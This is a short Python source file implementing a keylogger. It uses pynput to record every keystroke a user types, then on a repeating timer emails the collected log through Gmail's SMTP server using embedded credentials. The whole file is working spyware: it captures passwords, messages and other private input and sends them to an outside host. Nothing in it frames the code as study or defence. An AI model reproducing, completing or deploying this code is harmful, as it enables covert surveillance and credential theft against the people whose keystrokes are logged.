#!/usr/bin/env python
import pynput.keyboard
import threading
import smtplib

class Keylogger:
    
    def __init__(self, time_interval, email, password):
        # Constructor:runs automatically when the object is created
        self.log="Keylogger started..."
        self.interval=time_interval
        self.email=email
        self.password=password
        self.is_running=True

    def append_to_log(self,string):
        #  method to add to the log
        self.log=self.log+string

    def process_key_press(self,key):
        # Callback function triggered on every key press
        try:
            current_key=str(key.char)
        except AttributeError:
            # Handle special keys
            if key==key.space:
                current_key=" "
            else:
                current_key=" "+str(key)+" "
        
        self.append_to_log(current_key)

    def send_mail(self,email,password,message):
        # Function to send the log via email
        server=smtplib.SMTP("smtp.gmail.com",587)
        server.starttls()
        server.login(email,password)
        server.sendmail(email,email,message)
        server.quit()

    def report(self):
        # This function runs on a separate thread to send the log
        if self.log!="":
            print("Sending email...")
            self.send_mail(self.email,self.password,"\n\n"+self.log)
            self.log="" # Reset the log after sending
        
        # Setup the timer to call report() again after the interval
        timer=threading.Timer(self.interval,self.report)
        timer.start()

    def start(self):
        # Starts the keyboard listener and the reporting timer
        keyboard_listener=pynput.keyboard.Listener(on_press=self.process_key_press)
        with keyboard_listener:
            self.report() # Start the timer thread
            keyboard_listener.join()